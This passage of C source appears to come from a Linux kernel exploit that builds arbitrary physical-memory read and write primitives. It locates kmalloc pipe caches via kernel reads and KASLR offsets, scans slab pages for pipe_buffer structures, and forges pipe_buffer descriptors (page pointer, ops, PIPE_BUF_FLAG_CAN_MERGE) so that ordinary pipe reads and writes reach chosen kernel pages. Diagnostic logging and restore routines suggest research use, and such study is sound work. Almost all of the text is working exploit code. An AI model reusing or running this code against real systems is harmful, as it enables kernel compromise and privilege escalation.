  rmg_diag_checkpoint("pipe-parent-drain-close-done", PIPE_DRAIN, child);
#endif
  return base;
}

void reset_pipe_attempt(void) {
  memset(physrw_readback, 0, sizeof(physrw_readback));
  memset(physrw_after_write, 0, sizeof(physrw_after_write));
  physrw_read_ok = 0;
  physrw_write_ok = 0;
  physrw_read64_before = 0;
  physrw_read64_after = 0;
  physrw_write64_value = 0;
  physrw_read64_ok = 0;
  physrw_write64_ok = 0;
  physrw_restore_attempted = 0;
  physrw_restore_ok = 0;

  if (pipe_prepare_child > 0) {
    kill(pipe_prepare_child, SIGKILL);
    waitpid(pipe_prepare_child, NULL, 0);
    pipe_prepare_child = -1;
  }

  if (pipe_objects_ready) {
    for (size_t i = 0; i < PIPE_DRAIN; i++) {
      close(pipe_fds_drain[i][0]);
      close(pipe_fds_drain[i][1]);
    }
    for (size_t i = 0; i < PIPE_RECLAIM; i++) {
      close(pipe_fds_reclaim[i][0]);
      close(pipe_fds_reclaim[i][1]);
    }
    pipe_objects_ready = 0;
  }

#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
  if (p0_gate_holders_initialized) {
    for (size_t i = 0; i < PIPE_RECLAIM; i++) {
      if (p0_gate_holders[i][0] >= 0) {
        close(p0_gate_holders[i][0]);
      }
      if (p0_gate_holders[i][1] >= 0) {
        close(p0_gate_holders[i][1]);
      }
      p0_gate_holders[i][0] = -1;
      p0_gate_holders[i][1] = -1;
    }
    p0_gate_holders_initialized = 0;
  }
#endif

  pipebuf_page_base = 0;
  pipebuf_addr = 0;
  pipebuf_pipe_idx = -1;
  pipe_cache_gate_ok = 0;
  pipe_cache_page_index = -1;
  pipe_cache_slot_hit = -1;
  pipe_probe_found = 0;
  pipe_probe_page = 0;
  pipe_probe_ops = 0;
  pipe_probe_private = 0;
  pipe_probe_len = 0;
  pipe_probe_flags = 0;
  candidate_slab_cache = 0;
  atomic_store(&pipe_prepare_request, 0);
  atomic_store(&pipe_prepare_done, 0);
}

uintptr_t direct_to_page(uintptr_t addr) {
  uintptr_t pfn = (addr - DIRECT_MAP_BASE) >> PAGE_SHIFT;
  return VMEMMAP_START + pfn * STRUCT_PAGE_SIZE;
}

uintptr_t direct_to_head_page(int fd, uintptr_t addr) {
  uintptr_t page = direct_to_page(addr);
  uintptr_t head_addr = page + STRUCT_PAGE_COMPOUND_HEAD_OFF;
  uint64_t compound_head = kernel_read64(fd, head_addr);
  if (compound_head & 1) {
    return compound_head & ~1ULL;
  }
  return page;
}

uintptr_t page_to_direct(uintptr_t page) {
  uintptr_t pfn = (page - VMEMMAP_START) / STRUCT_PAGE_SIZE;
  return DIRECT_MAP_BASE + (pfn << PAGE_SHIFT);
}

static void pipe_reclaim_snapshot(
    const char *phase, uintptr_t base, size_t allocations) {
#if defined(RMG_DIAG_PIPE_PAGE_META_DURABLE) && \
    RMG_DIAG_PIPE_PAGE_META_DURABLE
  enum { PIPE_DIAG_CACHE_ID_LIMIT = 32 };
  static uintptr_t cache_id_ptrs[PIPE_DIAG_CACHE_ID_LIMIT];
  static size_t cache_id_count;
  char summary[256];
  size_t summary_used = 0;
  size_t cache_reads_ok = 0;
  uintptr_t block_page_meta_base =
      is_direct_ptr(base) ? direct_to_page(base) : 0;
  const size_t block_page_meta_size =
      (ORDER3_SIZE / PAGE_SIZE) * STRUCT_PAGE_SIZE;

  if (strcmp(phase, "skb-freed") == 0 ||
      strcmp(phase, "skb-drain-incomplete") == 0) {
    memset(cache_id_ptrs, 0, sizeof(cache_id_ptrs));
    cache_id_count = 0;
  }
  int prefix_len = snprintf(summary, sizeof(summary), "ph=%s", phase);
  if (prefix_len > 0 && (size_t)prefix_len < sizeof(summary))
    summary_used = (size_t)prefix_len;
#endif
#if !defined(RMG_DIAG_PAGE_IDENTITY) || !RMG_DIAG_PAGE_IDENTITY
  uintptr_t seen[ORDER3_SIZE / PAGE_SIZE];
  size_t seen_count = 0;
#endif
  for (size_t off = 0; off < ORDER3_SIZE; off += PAGE_SIZE) {
    uintptr_t page = base + off;
    uintptr_t head = direct_to_head_page(-1, page);
#if defined(RMG_DIAG_PAGE_IDENTITY) && RMG_DIAG_PAGE_IDENTITY
    uintptr_t page_meta = direct_to_page(page);
    uint64_t page_word08 = 0;
    errno = 0;
    ssize_t word08_ret = kernel_read_data(
        -1, page_meta + STRUCT_PAGE_COMPOUND_HEAD_OFF,
        &page_word08, sizeof(page_word08));
    int word08_errno = errno;
    if (word08_ret == (ssize_t)sizeof(page_word08))
      head = (page_word08 & 1) ? page_word08 & ~1ULL : page_meta;
#endif
    int duplicate = 0;
#if !defined(RMG_DIAG_PAGE_IDENTITY) || !RMG_DIAG_PAGE_IDENTITY
    for (size_t i = 0; i < seen_count; i++) {
      if (seen[i] == head) {
        duplicate = 1;
        break;
      }
    }
    if (duplicate) {
#if !defined(RMG_DIAG_PIPE_PAGE_META_DURABLE) || \
    !RMG_DIAG_PIPE_PAGE_META_DURABLE
      continue;
#endif
    } else {
      seen[seen_count++] = head;
    }
#else
    (void)duplicate;
#endif

    uint64_t slab_cache = 0;
    uint64_t page_type = 0;
    errno = 0;
    ssize_t cache_ret = kernel_read_data(
        -1, head + STRUCT_SLAB_CACHE_OFF, &slab_cache, sizeof(slab_cache));
    int cache_errno = errno;
    errno = 0;
    ssize_t type_ret = kernel_read_data(
        -1, head + STRUCT_PAGE_TYPE_OFF, &page_type, sizeof(page_type));
    int type_errno = errno;
#if defined(RMG_DIAG_PIPE_PAGE_META_DURABLE) && \
    RMG_DIAG_PIPE_PAGE_META_DURABLE
    int cache_id = 0;
    if (cache_ret == (ssize_t)sizeof(slab_cache))
      cache_reads_ok++;
    if (cache_ret == (ssize_t)sizeof(slab_cache) && slab_cache != 0) {
      size_t id_index = 0;
      while (id_index < cache_id_count &&
             cache_id_ptrs[id_index] != slab_cache)
        id_index++;
      if (id_index == cache_id_count &&
          cache_id_count < PIPE_DIAG_CACHE_ID_LIMIT) {
        cache_id_ptrs[cache_id_count++] = slab_cache;
      }
      cache_id = id_index < PIPE_DIAG_CACHE_ID_LIMIT
                     ? (int)id_index + 1
                     : PIPE_DIAG_CACHE_ID_LIMIT + 1;
    }
    char head_index[8] = "x";
    if (block_page_meta_base && head >= block_page_meta_base &&
        head - block_page_meta_base < block_page_meta_size &&
        (head - block_page_meta_base) % STRUCT_PAGE_SIZE == 0) {
      snprintf(head_index, sizeof(head_index), "%zu",
               (size_t)(head - block_page_meta_base) / STRUCT_PAGE_SIZE);
    }
    size_t page_index = off / PAGE_SIZE;
    if (summary_used < sizeof(summary)) {
      int entry_len = snprintf(
          summary + summary_used, sizeof(summary) - summary_used,
          ",p%zu:h%s:c%d:m%d:t%08x:r%d%d", page_index, head_index,
          cache_id,
          cache_ret == (ssize_t)sizeof(slab_cache) &&
              pipe_cache_matches(slab_cache),
          (uint32_t)page_type,
          cache_ret == (ssize_t)sizeof(slab_cache),
          type_ret == (ssize_t)sizeof(page_type));
      if (entry_len > 0 && (size_t)entry_len < sizeof(summary) - summary_used)
        summary_used += (size_t)entry_len;
    }
#endif
#if defined(RMG_DIAG_PAGE_IDENTITY) && RMG_DIAG_PAGE_IDENTITY
    uintptr_t pfn = (page - DIRECT_MAP_BASE) >> PAGE_SHIFT;
    pr_info("pipe reclaim snapshot phase=%s alloc=%zu page_off=%#zx "
            "page=%016zx pfn=%016zx meta=%016zx word08=%zd/%d:%016llx "
            "head=%016zx cache=%zd/%d:%016llx type=%zd/%d:%08x\n",
            phase, allocations, off, page, pfn, page_meta,
            word08_ret, word08_errno, (unsigned long long)page_word08, head,
            cache_ret, cache_errno, (unsigned long long)slab_cache,
            type_ret, type_errno, (uint32_t)page_type);
#else
    if (!duplicate) {
      pr_info("pipe reclaim snapshot phase=%s alloc=%zu page_off=%#zx "
              "head=%016zx cache=%zd/%d:%016llx type=%zd/%d:%08x\n",
              phase, allocations, off, head, cache_ret, cache_errno,
              (unsigned long long)slab_cache, type_ret, type_errno,
              (uint32_t)page_type);
    }
#endif
  }
#if defined(RMG_DIAG_PIPE_PAGE_META_DURABLE) && \
    RMG_DIAG_PIPE_PAGE_META_DURABLE
  rmg_diag_checkpoint_text("pipe-page-meta", allocations, cache_reads_ok,
                           summary);
#endif
}

uintptr_t pipe_buf_ops_addr(void) {
  return text_addr(ANON_PIPE_BUF_OPS);
}

static ssize_t pipe_cache_gate_read(int fd, uintptr_t target, void *out,
                                    size_t len, const char *label) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text("pipe-cache-read-start", target, len, label);
#endif
  errno = 0;
  ssize_t ret = kernel_read_data(fd, target, out, len);
  int saved_errno = errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text("pipe-cache-read-done",
                           (unsigned long long)(long long)ret,
                           (unsigned long long)saved_errno, label);
#endif
  errno = saved_errno;
  return ret;
}

int pipe_cache_matches(uint64_t slab_cache) {
  if (slab_cache == 0) {
    return 0;
  }
  if (KMALLOC_PIPE_INDEX == 10) {
    return slab_cache == kmalloc_normal_1k_cache ||
           slab_cache == kmalloc_cgroup_1k_cache;
  }
  if (KMALLOC_PIPE_INDEX == 11) {
    return slab_cache == kmalloc_normal_2k_cache ||
           slab_cache == kmalloc_cgroup_2k_cache;
  }
  return slab_cache == kmalloc_pipe_cache;
}

int pipe_reclaim_cache_gate(int fd) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pipe-cache-gate-enter", pipebuf_page_base,
                      (unsigned long long)(long long)fd);
#endif
  if (!is_direct_ptr(pipebuf_page_base)) {
    return 0;
  }

  pipe_cache_page_index = -1;
  pipe_cache_slot_hit = -1;
  memset(pipe_page_slab_cache, 0, sizeof(pipe_page_slab_cache));
  memset(pipe_page_type, 0, sizeof(pipe_page_type));

  uint64_t cache_slots[KMALLOC_CACHE_SLOTS];
  uint64_t canonical_slots[KMALLOC_CACHE_SLOTS];
  uint64_t runtime_alias_slots[KMALLOC_CACHE_SLOTS];
  uint64_t alias_first = 0;
  uint64_t canonical_first = 0;
  int64_t physvirt_offset_value = 0;
  uint64_t kimage_voffset_value = 0;
  memset(cache_slots, 0, sizeof(cache_slots));
  memset(canonical_slots, 0, sizeof(canonical_slots));
  memset(runtime_alias_slots, 0, sizeof(runtime_alias_slots));
  uintptr_t kmalloc_caches = data_addr(KMALLOC_CACHES);
  uintptr_t kmalloc_caches_canonical = kaslr_image_addr(KMALLOC_CACHES);
  uintptr_t physvirt_offset_canonical =
      kaslr_image_addr(PHYSVIRT_OFFSET_IMAGE);
  uintptr_t kimage_voffset_canonical =
      kaslr_image_addr(KIMAGE_VOFFSET_IMAGE);
  errno = 0;
  ssize_t physvirt_offset_ret = pipe_cache_gate_read(
      fd, physvirt_offset_canonical, &physvirt_offset_value,
      sizeof(physvirt_offset_value), "physvirt-offset");
  int physvirt_offset_errno = errno;
  errno = 0;
  ssize_t kimage_voffset_ret = pipe_cache_gate_read(
      fd, kimage_voffset_canonical, &kimage_voffset_value,
      sizeof(kimage_voffset_value), "kimage-voffset");
  int kimage_voffset_errno = errno;
  uintptr_t kmalloc_caches_phys = 0;
  uintptr_t kmalloc_caches_runtime_alias = 0;
  ssize_t runtime_alias_table_ret = -1;
  int runtime_alias_table_errno = 0;
  if (physvirt_offset_ret == (ssize_t)sizeof(physvirt_offset_value) &&
      kimage_voffset_ret == (ssize_t)sizeof(kimage_voffset_value)) {
    kmalloc_caches_phys =
        kmalloc_caches_canonical - (uintptr_t)kimage_voffset_value;
    kmalloc_caches_runtime_alias =
        kmalloc_caches_phys - (uintptr_t)physvirt_offset_value;
    errno = 0;
    runtime_alias_table_ret = pipe_cache_gate_read(
        fd, kmalloc_caches_runtime_alias, runtime_alias_slots,
        sizeof(runtime_alias_slots), "runtime-alias-table");
    runtime_alias_table_errno = errno;
  }
  int runtime_alias_matches_canonical = 0;
  errno = 0;
  ssize_t alias_word_ret =
      pipe_cache_gate_read(fd, kmalloc_caches, &alias_first,
                           sizeof(alias_first), "alias-word");
  int alias_word_errno = errno;
  errno = 0;
  ssize_t canonical_word_ret = pipe_cache_gate_read(
      fd, kmalloc_caches_canonical, &canonical_first, sizeof(canonical_first),
      "canonical-word");
  int canonical_word_errno = errno;
  errno = 0;
  ssize_t alias_table_ret = pipe_cache_gate_read(
      fd, kmalloc_caches, cache_slots, sizeof(cache_slots), "alias-table");
  int alias_table_errno = errno;
  errno = 0;
  ssize_t canonical_table_ret = pipe_cache_gate_read(
      fd, kmalloc_caches_canonical, canonical_slots, sizeof(canonical_slots),
      "canonical-table");
  int canonical_table_errno = errno;
  /* Compare complete snapshots after both reads have completed. */
  runtime_alias_matches_canonical =
      runtime_alias_table_ret == (ssize_t)sizeof(runtime_alias_slots) &&
      canonical_table_ret == (ssize_t)sizeof(canonical_slots) &&
      memcmp(runtime_alias_slots, canonical_slots,
             sizeof(runtime_alias_slots)) == 0;
  /* data_addr() still uses the profile's static physical load address. On
   * this firmware it points at a different mapping for kmalloc_caches. Only
   * let the cache gate consume the runtime-derived alias after a complete
   * byte-for-byte check against the canonical image mapping. */
  int cache_table_valid = runtime_alias_matches_canonical;
  if (cache_table_valid) {
    memcpy(cache_slots, runtime_alias_slots, sizeof(cache_slots));
  } else {
    memset(cache_slots, 0, sizeof(cache_slots));
  }
  pr_info("pipe live map globals physvirt_addr=%016zx ret=%zd/%d "
          "value=%016llx kimage_addr=%016zx ret=%zd/%d value=%016llx\n",
          physvirt_offset_canonical, physvirt_offset_ret,
          physvirt_offset_errno,
          (unsigned long long)(uint64_t)physvirt_offset_value,
          kimage_voffset_canonical, kimage_voffset_ret,
          kimage_voffset_errno,
          (unsigned long long)kimage_voffset_value);
  pr_info("pipe live map kmalloc_caches canonical=%016zx phys=%016zx "
          "runtime_alias=%016zx table=%zd/%d match=%d q0=%016llx "
          "q10=%016llx\n",
          kmalloc_caches_canonical, kmalloc_caches_phys,
          kmalloc_caches_runtime_alias, runtime_alias_table_ret,
          runtime_alias_table_errno, runtime_alias_matches_canonical,
          (unsigned long long)runtime_alias_slots[0],
          (unsigned long long)runtime_alias_slots[10]);
  pr_info("pipe cache table alias=%016zx canonical=%016zx bytes=%zu "
          "word=%zd/%d:%016llx,%zd/%d:%016llx "
          "table=%zd/%d,%zd/%d q0=%016llx,%016llx q10=%016llx,%016llx\n",
          kmalloc_caches, kmalloc_caches_canonical, sizeof(cache_slots),
          alias_word_ret, alias_word_errno,
          (unsigned long long)alias_first,
          canonical_word_ret, canonical_word_errno,
          (unsigned long long)canonical_first,
          alias_table_ret, alias_table_errno,
          canonical_table_ret, canonical_table_errno,
          (unsigned long long)cache_slots[0],
          (unsigned long long)canonical_slots[0],
          (unsigned long long)cache_slots[10],
          (unsigned long long)canonical_slots[10]);
  kmalloc_normal_1k_cache =
    cache_slots[KMALLOC_NORMAL_TYPE * KMALLOC_BUCKETS + 10];
  kmalloc_normal_2k_cache =
    cache_slots[KMALLOC_NORMAL_TYPE * KMALLOC_BUCKETS + 11];
  kmalloc_cgroup_1k_cache =
    cache_slots[KMALLOC_CGROUP_TYPE * KMALLOC_BUCKETS + 10];
  kmalloc_cgroup_2k_cache =
    cache_slots[KMALLOC_CGROUP_TYPE * KMALLOC_BUCKETS + 11];

  const size_t pipe_cache_slot =
      KMALLOC_CGROUP_TYPE * KMALLOC_BUCKETS + KMALLOC_PIPE_INDEX;
  kmalloc_pipe_cache =
      cache_table_valid && pipe_cache_slot < KMALLOC_CACHE_SLOTS
          ? cache_slots[pipe_cache_slot]
          : 0;
  pr_info("pipe caches normal1k=%016zx normal2k=%016zx "
          "cgroup1k=%016zx cgroup2k=%016zx selected=%016zx\n",
          kmalloc_normal_1k_cache, kmalloc_normal_2k_cache,
          kmalloc_cgroup_1k_cache, kmalloc_cgroup_2k_cache,
          kmalloc_pipe_cache);
  for (size_t off = 0; off < ORDER3_SIZE; off += PAGE_SIZE) {
    uintptr_t page = pipebuf_page_base + off;
    uintptr_t head = direct_to_head_page(fd, page);
    uint64_t cache08 = kernel_read64(fd, head + 0x08);
    uint64_t cache10 = kernel_read64(fd, head + 0x10);
    uint64_t cache18 = kernel_read64(fd, head + 0x18);
    uint64_t cache20 = kernel_read64(fd, head + 0x20);
    uint64_t slab_cache = kernel_read64(fd, head + STRUCT_SLAB_CACHE_OFF);
    uintptr_t type_addr = head + STRUCT_PAGE_TYPE_OFF;
    uint32_t page_type = (uint32_t)kernel_read64(fd, type_addr);
    pipe_page_slab_cache[off / PAGE_SIZE] = slab_cache;
    pipe_page_type[off / PAGE_SIZE] = page_type;
    int cache_match = pipe_cache_matches(slab_cache);
    pr_info("pipe page idx=%zu page=%016zx head=%016zx "
            "cache08=%016llx cache10=%016llx cache18=%016llx "
            "cache20=%016llx type=%08x match=%d\n",
            off / PAGE_SIZE, page, head,
            (unsigned long long)cache08,
            (unsigned long long)cache10,
            (unsigned long long)cache18,
            (unsigned long long)cache20, page_type, cache_match);
    if (off == 0 || cache_match) {
      candidate_slab_cache = slab_cache;
    }
    for (int slot = 0; slot < KMALLOC_CACHE_SLOTS; slot++) {
      if (slab_cache != 0 && cache_slots[slot] == slab_cache) {
        pipe_cache_slot_hit = slot;
      }
    }
    if (cache_match) {
      pipebuf_page_base = page;
      pipe_cache_page_index = off / PAGE_SIZE;
      pipe_cache_gate_ok = 1;
      return 1;
    }
  }

  pipe_cache_gate_ok = 0;
  return 0;
}

int read_pipe_slab(int fd, uintptr_t base, unsigned char *slab) {
  for (size_t off = 0; off < ORDER3_SIZE; off += PIPE_SCAN_CHUNK) {
    errno = 0;
    ssize_t got = kernel_read_data(
        fd, base + off, slab + off, PIPE_SCAN_CHUNK);
    if (got != PIPE_SCAN_CHUNK) {
      pr_warning("pipe slab read off=%#zx target=%016zx ret=%zd errno=%d\n",
                 off, base + off, got, errno);
      return 0;
    }
  }
  return 1;
}

int find_pipe_buffer(int fd, uintptr_t base) {
  unsigned char slab[ORDER3_SIZE];
  pipebuf_addr = 0;
  pipebuf_pipe_idx = -1;
  pipe_probe_found = 0;
  pipe_probe_page = 0;
  pipe_probe_ops = 0;
  pipe_probe_private = 0;
  pipe_probe_len = 0;
  pipe_probe_flags = 0;
  pipe_scan_vmemmap = 0;
  pipe_scan_ops = 0;
  pipe_scan_len = 0;
  pipe_scan_first_page = 0;
  pipe_scan_first_ops = 0;
  pipe_scan_first_len = 0;
  pipe_scan_first_flags = 0;
  pipe_scan_q0 = 0;
  pipe_scan_q1 = 0;
  pipe_scan_q2 = 0;
  pipe_scan_q3 = 0;
  if (!read_pipe_slab(fd, base, slab)) {
    return 0;
  }
  memcpy(&pipe_scan_q0, slab + 0x00, 8);
  memcpy(&pipe_scan_q1, slab + 0x08, 8);
  memcpy(&pipe_scan_q2, slab + 0x10, 8);
  memcpy(&pipe_scan_q3, slab + 0x18, 8);

  for (size_t off = 0; off + sizeof(struct user_pipe_buffer) <= ORDER3_SIZE;
       off += 8) {
    struct user_pipe_buffer pb;
    memcpy(&pb, slab + off, sizeof(pb));
    if (pb.page >= VMEMMAP_START && pb.page < VMEMMAP_END) {
      pipe_scan_vmemmap++;
      if (pipe_scan_first_page == 0) {
        pipe_scan_first_page = pb.page;
        pipe_scan_first_ops = pb.ops;
        pipe_scan_first_len = pb.len;
        pipe_scan_first_flags = pb.flags;
      }
    } else {
      continue;
    }
    if (pb.ops == pipe_buf_ops_addr()) {
      pipe_scan_ops++;
    }
    if (pb.len > 0 && pb.len <= PIPE_RECLAIM) {
      pipe_scan_len++;
    }
    if (pb.offset != 0 || pb.ops != pipe_buf_ops_addr() ||
        pb.flags != PIPE_BUF_FLAG_CAN_MERGE || pb.private != 0) {
      continue;
    }
    if (pb.len == 0 || pb.len > PIPE_RECLAIM) {
      continue;
    }

    pipebuf_addr = base + off;
    pipebuf_pipe_idx = (int)pb.len - 1;
    pipe_probe_found = 1;
    pipe_probe_page = pb.page;
    pipe_probe_ops = pb.ops;
    pipe_probe_private = pb.private;
    pipe_probe_len = pb.len;
    pipe_probe_flags = pb.flags;
    return 1;
  }

  return 0;
}

static int pipe_buffer_descriptor_matches(
    int fd, uintptr_t buf_addr, const struct user_pipe_buffer *expected,
    const char *phase) {
  struct user_pipe_buffer actual;
  memset(&actual, 0, sizeof(actual));
  errno = 0;
  ssize_t got = kernel_read_data(fd, buf_addr, &actual, sizeof(actual));
  int read_errno = errno;
  int matches = got == (ssize_t)sizeof(actual) &&
                memcmp(&actual, expected, sizeof(actual)) == 0;
  pr_info("pipe-buffer descriptor %s read=%zd/%d match=%d "
          "addr=%016zx\n", phase, got, read_errno, matches, buf_addr);
  return matches;
}

static int restore_pipe_buffer_descriptor(
    int fd, uintptr_t buf_addr, const struct user_pipe_buffer *saved,
    const char *operation) {
  for (int attempt = 1; attempt <= 2; attempt++) {
    errno = 0;
    ssize_t wrote = kernel_write_data(fd, buf_addr, saved, sizeof(*saved));
    int write_errno = errno;
    struct user_pipe_buffer actual;
    memset(&actual, 0, sizeof(actual));
    errno = 0;
    ssize_t got = kernel_read_data(fd, buf_addr, &actual, sizeof(actual));
    int read_errno = errno;
    int restored = got == (ssize_t)sizeof(actual) &&
                   memcmp(&actual, saved, sizeof(actual)) == 0;
    pr_info("pipe-buffer descriptor restore op=%s attempt=%d "
            "write=%zd/%d read=%zd/%d match=%d\n",
            operation, attempt, wrote, write_errno, got, read_errno,
            restored);
    if (restored)
      return 1;
  }
  pr_error("pipe-buffer descriptor restore could not be verified op=%s "
           "addr=%016zx\n", operation, buf_addr);
  errno = EIO;
  return 0;
}

static int install_pipe_buffer_descriptor(
    int fd, uintptr_t buf_addr, const struct user_pipe_buffer *replacement,
    const struct user_pipe_buffer *saved, const char *operation) {
  errno = 0;
  ssize_t wrote = kernel_write_data(fd, buf_addr, replacement,
                                    sizeof(*replacement));
  int write_errno = errno;
  int installed = wrote == (ssize_t)sizeof(*replacement) &&
                  pipe_buffer_descriptor_matches(
                      fd, buf_addr, replacement, "install-readback");
  if (installed)
    return 1;

  pr_error("pipe-buffer descriptor install failed op=%s write=%zd/%d; "
           "attempting restore\n", operation, wrote, write_errno);
  if (!restore_pipe_buffer_descriptor(fd, buf_addr, saved, operation)) {
    errno = EIO;
    return 0;
  }
  errno = write_errno ? write_errno : EIO;
  return 0;
}

int pipe_phys_read(
    int fd, int pipefd[2], uintptr_t buf_addr, uintptr_t direct_addr,
    void *out, size_t len) {
  struct user_pipe_buffer saved;
  if (!pipefd || !out || len == 0 || len >= PAGE_SIZE ||
      !is_direct_ptr(direct_addr) ||
      (direct_addr & (PAGE_SIZE - 1)) + len > PAGE_SIZE) {
    errno = EINVAL;
    return 0;
  }
  if (kernel_read_data(fd, buf_addr, &saved, sizeof(saved)) !=
      (ssize_t)sizeof(saved)) {
    return 0;
  }

  struct user_pipe_buffer pb = saved;
  pb.page = direct_to_page(direct_addr);
  pb.offset = direct_addr & (PAGE_SIZE - 1);
  pb.len = len + 1;
  pb.ops = pipe_buf_ops_addr();
  pb.flags = PIPE_BUF_FLAG_CAN_MERGE;
  pb.private = 0;

  if (!install_pipe_buffer_descriptor(fd, buf_addr, &pb, &saved, "read"))
    return 0;

  errno = 0;
  ssize_t got = read(pipefd[0], out, len);
  int read_errno = errno;
  int read_ok = got == (ssize_t)len;
  int restore_ok = restore_pipe_buffer_descriptor(
      fd, buf_addr, &saved, "read");
  if (!restore_ok) {
    errno = EIO;
    return 0;
  }
  if (!read_ok) {
    errno = read_errno ? read_errno : EIO;
    pr_warning("pipe phys read failed ret=%zd expected=%zu errno=%d\n",
               got, len, errno);
    return 0;
  }
  return 1;
}

int pipe_phys_write(
    int fd, int pipefd[2], uintptr_t buf_addr, uintptr_t direct_addr,
    const void *data, size_t len) {
  struct user_pipe_buffer saved;
  if (!pipefd || !data || len == 0 || len >= PAGE_SIZE ||
      !is_direct_ptr(direct_addr) ||
      (direct_addr & (PAGE_SIZE - 1)) + len > PAGE_SIZE) {
    errno = EINVAL;
    return 0;
  }
  if (kernel_read_data(fd, buf_addr, &saved, sizeof(saved)) !=
      (ssize_t)sizeof(saved)) {
    return 0;
  }

  struct user_pipe_buffer pb = saved;
  pb.page = direct_to_page(direct_addr);
  pb.offset = direct_addr & (PAGE_SIZE - 1);
  pb.len = 0;
  pb.ops = pipe_buf_ops_addr();
  pb.flags = PIPE_BUF_FLAG_CAN_MERGE;
  pb.private = 0;

  if (!install_pipe_buffer_descriptor(fd, buf_addr, &pb, &saved, "write"))
    return 0;

  errno = 0;
  ssize_t wrote = write(pipefd[1], data, len);
  int write_errno = errno;
  int write_ok = wrote == (ssize_t)len;
  int restore_ok = restore_pipe_buffer_descriptor(
      fd, buf_addr, &saved, "write");
  if (!restore_ok) {
    errno = EIO;
    return 0;
  }
  if (!write_ok) {
    errno = write_errno ? write_errno : EIO;
    pr_warning("pipe phys write failed ret=%zd expected=%zu errno=%d\n",
               wrote, len, errno);
    return 0;
  }
  return 1;
}

void forge_pipe_buffers_on_page(
    int fd, uintptr_t base, uintptr_t direct_addr, size_t len, int for_write) {
  struct user_pipe_buffer pb;
  memset(&pb, 0, sizeof(pb));
  pb.page = direct_to_page(direct_addr);
  pb.offset = direct_addr & (PAGE_SIZE - 1);
  pb.len = for_write ? 0 : len + 1;
  pb.ops = pipe_buf_ops_addr();
  pb.flags = PIPE_BUF_FLAG_CAN_MERGE;

  for (size_t off = 0; off < PIPE_SLAB_SIZE; off += PIPE_OBJECT_SIZE) {
    kernel_write_data(fd, base + off, &pb, sizeof(pb));
  }
}

int pipe_phys_read_data(int fd, uintptr_t direct_addr, void *out, size_t len) {
  if (pipebuf_page_base == 0 || pipebuf_pipe_idx < 0) {
    return 0;
  }
  if (!is_direct_ptr(direct_addr) ||
      (direct_addr & (PAGE_SIZE - 1)) + len > PAGE_SIZE) {
    return 0;
  }

  if (pipebuf_addr) {
    int *pipefd = pipe_fds_reclaim[pipebuf_pipe_idx];
    return pipe_phys_read(fd, pipefd, pipebuf_addr, direct_addr, out, len);
  } else {
    forge_pipe_buffers_on_page(fd, pipebuf_page_base, direct_addr, len, 0);
    ssize_t got = read(pipe_fds_reclaim[pipebuf_pipe_idx][0], out, len);
    return got == (ssize_t)len;
  }
}

int pipe_phys_write_data(
    int fd, uintptr_t direct_addr, const void *data, size_t len) {
  if (pipebuf_page_base == 0 || pipebuf_pipe_idx < 0) {
    return 0;
  }
  if (!is_direct_ptr(direct_addr) ||
      (direct_addr & (PAGE_SIZE - 1)) + len > PAGE_SIZE) {
    return 0;
  }

  if (pipebuf_addr) {
    int *pipefd = pipe_fds_reclaim[pipebuf_pipe_idx];
    return pipe_phys_write(fd, pipefd, pipebuf_addr, direct_addr, data, len);
  } else {
    forge_pipe_buffers_on_page(fd, pipebuf_page_base, direct_addr, len, 1);
    ssize_t wrote = write(pipe_fds_reclaim[pipebuf_pipe_idx][1], data, len);
    return wrote == (ssize_t)len;
  }
}

uint64_t pipe_read64(int fd, uintptr_t direct_addr) {
  uint64_t value = 0;
  pipe_phys_read_data(fd, direct_addr, &value, sizeof(value));
  return value;
}

int pipe_write64(int fd, uintptr_t direct_addr, uint64_t value) {
  return pipe_phys_write_data(fd, direct_addr, &value, sizeof(value));
}

static int restore_pipe_proof_region(int fd, uintptr_t addr,
                                     const void *saved, size_t len,
                                     const char *region) {
  unsigned char kernel_check[64] = {0};
  unsigned char pipe_check[64] = {0};
  int pipe_write_ok = 0;
  int pipe_read_ok = 0;
  ssize_t kernel_read = -1;
  ssize_t fallback_write = -1;

  if (!saved || len == 0 || len > sizeof(kernel_check)) {
    pr_error("physrw restore refused invalid region=%s len=%zu\n",
             region, len);
    return 0;
  }

  pipe_write_ok = pipe_phys_write_data(fd, addr, saved, len);
  kernel_read = kernel_read_data(fd, addr, kernel_check, len);
  if (kernel_read != (ssize_t)len ||
      memcmp(kernel_check, saved, len) != 0) {
    fallback_write = kernel_write_data(fd, addr, saved, len);
    memset(kernel_check, 0, sizeof(kernel_check));
    kernel_read = kernel_read_data(fd, addr, kernel_check, len);
  }
  pipe_read_ok = pipe_phys_read_data(fd, addr, pipe_check, len);

  int restored = kernel_read == (ssize_t)len &&
                 memcmp(kernel_check, saved, len) == 0 && pipe_read_ok &&
                 memcmp(pipe_check, saved, len) == 0;
  pr_info("physrw restore region=%s pipe_write=%d fallback=%zd "
          "kernel_read=%zd pipe_read=%d ok=%d\n",
          region, pipe_write_ok, fallback_write, kernel_read,
          pipe_read_ok, restored);
  return restored;
}

static int run_pipe_physrw_scratch_proof(int fd) {
  char overwrite[] = PHYS_WRITE_TAG;
  unsigned char saved_bytes[sizeof(PHYS_READ_TAG)] = {0};
  unsigned char expected_zero_bytes[sizeof(PHYS_READ_TAG)] = {0};
  uint64_t saved64 = UINT64_MAX;
  uint64_t expected_zero64 = 0;
  uint64_t pipe_saved64 = UINT64_MAX;
  uint64_t pipe_after64 = 0;
  unsigned char pipe_before[sizeof(PHYS_READ_TAG)] = {0};
  int string_write_started = 0;
  int write64_started = 0;
  int restore_string_ok = 1;
  int restore64_ok = 1;
  int proof_ok = 0;

  physrw_read_ok = 0;
  physrw_write_ok = 0;
  physrw_read64_before = 0;
  physrw_read64_after = 0;
  physrw_write64_value = PHYS64_NEXT;
  physrw_read64_ok = 0;
  physrw_write64_ok = 0;
  physrw_restore_attempted = 0;
  physrw_restore_ok = 0;
  memset(physrw_readback, 0, sizeof(physrw_readback));
  memset(physrw_after_write, 0, sizeof(physrw_after_write));

  if (!page_base || pipebuf_page_base == 0 || pipebuf_pipe_idx < 0) {
    pr_error("physrw proof has no prepared page or correlated pipe\n");
    return 0;
  }

